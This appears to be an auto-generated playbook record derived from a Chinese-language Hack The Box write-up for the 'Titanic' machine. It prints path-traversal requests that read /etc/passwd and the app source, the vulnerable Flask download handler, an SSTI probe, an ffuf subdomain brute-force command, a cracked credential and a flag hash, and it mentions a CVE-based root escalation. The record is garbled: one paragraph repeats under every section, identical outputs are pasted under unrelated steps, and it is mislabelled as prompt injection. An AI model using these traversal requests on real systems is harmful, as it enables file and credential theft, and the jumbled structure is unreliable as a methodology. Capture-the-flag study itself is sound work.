# Titanic

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4A049C0AFC66B990`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/unclasified/Titanic/index.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/Titanic/index.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** CTF 11
**Difficulty:** easy

## Description

添加 hosts 记录之后，尝试访问 页面上只有一个预定船票的交互点 上传数据之后，会返回一个 json 数据 注意到页面指纹，可能存在有 SSTI 漏洞 尝试使用基本的测试 payload 并未起效 在查看网络通信的过程中，发现其存在有路劲穿越漏洞 参考 Flask 常见的开发守则，尝试读取程序源码 经过简单的代码审计，其并未存在有 RCE 的利用可能性

## Concept

添加 hosts 记录之后，尝试访问 页面上只有一个预定船票的交互点 上传数据之后，会返回一个 json 数据 注意到页面指纹，可能存在有 SSTI 漏洞 尝试使用基本的测试 payload 并未起效 在查看网络通信的过程中，发现其存在有路劲穿越漏洞 参考 Flask 常见的开发守则，尝试读取程序源码 经过简单的代码审计，其并未存在有 RCE 的利用可能性

## Objective

Reproduce the documented solution for Titanic and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Port 80 Web Service
- Port 80 Web Service (command 2)
- Port 80 Web Service (command 3)
- 分析环境信息

## Tools

nmap, ffuf, wget, netcat, python, file, tcpdump, hashcat, docker

## Phases

### analysis: Port 80 Web Service

添加 hosts 记录之后，尝试访问 页面上只有一个预定船票的交互点 上传数据之后，会返回一个 json 数据 注意到页面指纹，可能存在有 SSTI 漏洞 尝试使用基本的测试 payload 并未起效 在查看网络通信的过程中，发现其存在有路劲穿越漏洞 参考 Flask 常见的开发守则，尝试读取程序源码 经过简单的代码审计，其并未存在有 RCE 的利用可能性

Documented artifact:
{
    "name": "vaalacat/push_f12",
    "email": "12@12.com",
    "phone": "12",
    "date": "1212-12-12",
    "cabin": "Standard"
}

**Expected:** ┌──(randark ㉿ kali)-[~]
└─$ http get http://titanic.htb/download?ticket=../../../../../../etc/hostname
HTTP/1.1 200 OK
Cache-Control: no-cache
Connection: Keep-Alive
Content-Disposition: attachment; filename="../../../../../../etc/hostname"
Content-Length: 8
Content-Type: application/octet-stream
Date: Fri, 28 Mar 2025 07:12:36 GMT
ETag: "1722523321.3563066-8-1490357844"
Keep-Alive: timeout=5, max=100
Last-Modified: Thu, 01 Aug 2024 14:42:01 GMT
Server: Werkzeug/3.0.3 Python/3.10.12

titanic

### analysis: Port 80 Web Service (command 2)

添加 hosts 记录之后，尝试访问 页面上只有一个预定船票的交互点 上传数据之后，会返回一个 json 数据 注意到页面指纹，可能存在有 SSTI 漏洞 尝试使用基本的测试 payload 并未起效 在查看网络通信的过程中，发现其存在有路劲穿越漏洞 参考 Flask 常见的开发守则，尝试读取程序源码 经过简单的代码审计，其并未存在有 RCE 的利用可能性

Documented artifact:
{
    "name": "{{7+7}}",
    "email": "{{7+7}}@1.com",
    "phone": "{{7+7}}",
    "date": "1212-12-12",
    "cabin": "Standard"
}

**Expected:** ┌──(randark ㉿ kali)-[~]
└─$ http get http://titanic.htb/download?ticket=../../../../../../etc/hostname
HTTP/1.1 200 OK
Cache-Control: no-cache
Connection: Keep-Alive
Content-Disposition: attachment; filename="../../../../../../etc/hostname"
Content-Length: 8
Content-Type: application/octet-stream
Date: Fri, 28 Mar 2025 07:12:36 GMT
ETag: "1722523321.3563066-8-1490357844"
Keep-Alive: timeout=5, max=100
Last-Modified: Thu, 01 Aug 2024 14:42:01 GMT
Server: Werkzeug/3.0.3 Python/3.10.12

titanic

### analysis: Port 80 Web Service (command 3)

添加 hosts 记录之后，尝试访问 页面上只有一个预定船票的交互点 上传数据之后，会返回一个 json 数据 注意到页面指纹，可能存在有 SSTI 漏洞 尝试使用基本的测试 payload 并未起效 在查看网络通信的过程中，发现其存在有路劲穿越漏洞 参考 Flask 常见的开发守则，尝试读取程序源码 经过简单的代码审计，其并未存在有 RCE 的利用可能性

```python
# http get http://titanic.htb/download?ticket=../app.py
from flask import Flask, request, jsonify, send_file, render_template, redirect, url_for, Response
import os
import json
from uuid import uuid4

app = Flask(__name__)

# Directory to save the JSON files
TICKETS_DIR = "tickets"

# Ensure the directory exists
if not os.path.exists(TICKETS_DIR):
    os.makedirs(TICKETS_DIR)

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/book', methods=['POST'])
def book_ticket():
    data = {
        "name": request.form['name'],
        "email": request.form['email'],
        "phone": request.form['phone'],
        "date": request.form['date'],
        "cabin": request.form['cabin']
    }

    # Generate a unique ID for the ticket
    ticket_id = str(uuid4())
    json_filename = f"{ticket_id}.json"
    json_filepath = os.path.join(TICKETS_DIR, json_filename)

    # Save the data as a JSON file
    with open(json_filepath, 'w') as json_file:
        json.dump(data, json_file)

    # Redirect to the download URL with the ticket filename
    return redirect(url_for('download_ticket', ticket=json_filename))

@app.route('/download', methods=['GET'])
def download_ticket():
    ticket = request.args.get('ticket')
    if not ticket:
        return jsonify({"error": "Ticket parameter is required"}), 400

    json_filepath = os.path.join(TICKETS_DIR, ticket)

    if os.path.exists(json_filepath):
        return send_file(json_filepath, as_attachment=True, download_name=ticket)
    else:
        return jsonify({"error": "Ticket not found"}), 404

if __name__ == '__main__':
    app.run(host='127.0.0.1', port=5000)
```

**Expected:** ┌──(randark ㉿ kali)-[~]
└─$ http get http://titanic.htb/download?ticket=../../../../../../etc/hostname
HTTP/1.1 200 OK
Cache-Control: no-cache
Connection: Keep-Alive
Content-Disposition: attachment; filename="../../../../../../etc/hostname"
Content-Length: 8
Content-Type: application/octet-stream
Date: Fri, 28 Mar 2025 07:12:36 GMT
ETag: "1722523321.3563066-8-1490357844"
Keep-Alive: timeout=5, max=100
Last-Modified: Thu, 01 Aug 2024 14:42:01 GMT
Server: Werkzeug/3.0.3 Python/3.10.12

titanic

### analysis: 分析环境信息

尝试读取 /etc/passwd 的文件内容 在其中分析存在有以下用户账户

**Expected:** root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Network Management,,,:/run/systemd:/usr/sbin
...
root:x:0:0:root:/root:/bin/bash
developer:x:1000:1000:developer:/home/developer:/bin/bash

### flag_recovery: FLAG - USER

通过路径穿越，可以得到 1e8046aa82b0f33c2eb157145fc6cf9c └─$ ffuf -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt:FUZZ -u http://titanic.htb -H 'Host: FUZZ.titanic.htb' -fc 301 /'_\ /'_\ /'_\ /\ \/ /\ \/ /\ \/ \ \ ,\\ \ ,\/\ \/\ \ \ \ ,\ \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/ \ \_\ \ \_\ \ \/ \ \_\ \/_/ \/_/ \/_/ \/_/ v2.1.0-dev :: Method : GET :: URL : http://titanic.htb :: Wordlist : FUZZ: /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt :: Header : Ho

Documented artifact:
## Gitea Database Leak

添加 hosts 记录之后，尝试访问

在 Gitea 中，可以发现两个储存库

在 `http://dev.titanic.htb/developer/docker-config` 中，可以得到以下信息

**Expected:** ## Subdomain Brute

尝试对子域名进行爆破
...
同时，确定 Gitea 的版本是 `1.22.1`

根据 Gitea 的官方文档，可以推断数据库文件可能位于 `/home/developer/gitea/data/gitea/gitea.db`
...
同时在网上，找到这份 [gitea2hashcat.py](https://gist.github.com/h4rithd/0c5da36a0274904cafb84871cf14e271)
...
运行后，可以得到 Gitea 的身份凭据哈希
...
尝试使用 Hashcat 对凭据哈希进行爆破
...
得到了一份用户凭据 `developer:25282528`

## User - developer
...
## 提权至 root

使用 `linpeas.sh` 分析提权可能性
...
未发现有用的提权信息

尝试使用 `pspy` 监控系统进程
...
同时查看脚本内容
...
推测是存在有一个不可见的定时任务，尝试使用 `CVE-2024-41817` 进行提权
...
稍等片刻，即可收到回连的shell
...
## FLAG - ROOT

### flag_recovery: FLAG - USER (command 2)

通过路径穿越，可以得到 1e8046aa82b0f33c2eb157145fc6cf9c └─$ ffuf -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt:FUZZ -u http://titanic.htb -H 'Host: FUZZ.titanic.htb' -fc 301 /'_\ /'_\ /'_\ /\ \/ /\ \/ /\ \/ \ \ ,\\ \ ,\/\ \/\ \ \ \ ,\ \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/ \ \_\ \ \_\ \ \/ \ \_\ \/_/ \/_/ \/_/ \/_/ v2.1.0-dev :: Method : GET :: URL : http://titanic.htb :: Wordlist : FUZZ: /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt :: Header : Ho

**Expected:** ## Subdomain Brute

尝试对子域名进行爆破
...
同时，确定 Gitea 的版本是 `1.22.1`

根据 Gitea 的官方文档，可以推断数据库文件可能位于 `/home/developer/gitea/data/gitea/gitea.db`
...
同时在网上，找到这份 [gitea2hashcat.py](https://gist.github.com/h4rithd/0c5da36a0274904cafb84871cf14e271)
...
运行后，可以得到 Gitea 的身份凭据哈希
...
尝试使用 Hashcat 对凭据哈希进行爆破
...
得到了一份用户凭据 `developer:25282528`

## User - developer
...
## 提权至 root

使用 `linpeas.sh` 分析提权可能性
...
未发现有用的提权信息

尝试使用 `pspy` 监控系统进程
...
同时查看脚本内容
...
推测是存在有一个不可见的定时任务，尝试使用 `CVE-2024-41817` 进行提权
...
稍等片刻，即可收到回连的shell
...
## FLAG - ROOT

### flag_recovery: FLAG - USER (command 3)

通过路径穿越，可以得到 1e8046aa82b0f33c2eb157145fc6cf9c └─$ ffuf -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt:FUZZ -u http://titanic.htb -H 'Host: FUZZ.titanic.htb' -fc 301 /'_\ /'_\ /'_\ /\ \/ /\ \/ /\ \/ \ \ ,\\ \ ,\/\ \/\ \ \ \ ,\ \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/ \ \_\ \ \_\ \ \/ \ \_\ \/_/ \/_/ \/_/ \/_/ v2.1.0-dev :: Method : GET :: URL : http://titanic.htb :: Wordlist : FUZZ: /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt :: Header : Ho

**Expected:** ## Subdomain Brute

尝试对子域名进行爆破
...
同时，确定 Gitea 的版本是 `1.22.1`

根据 Gitea 的官方文档，可以推断数据库文件可能位于 `/home/developer/gitea/data/gitea/gitea.db`
...
同时在网上，找到这份 [gitea2hashcat.py](https://gist.github.com/h4rithd/0c5da36a0274904cafb84871cf14e271)
...
运行后，可以得到 Gitea 的身份凭据哈希
...
尝试使用 Hashcat 对凭据哈希进行爆破
...
得到了一份用户凭据 `developer:25282528`

## User - developer
...
## 提权至 root

使用 `linpeas.sh` 分析提权可能性
...
未发现有用的提权信息

尝试使用 `pspy` 监控系统进程
...
同时查看脚本内容
...
推测是存在有一个不可见的定时任务，尝试使用 `CVE-2024-41817` 进行提权
...
稍等片刻，即可收到回连的shell
...
## FLAG - ROOT

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/unclasified/Titanic/index.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/Titanic/index.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
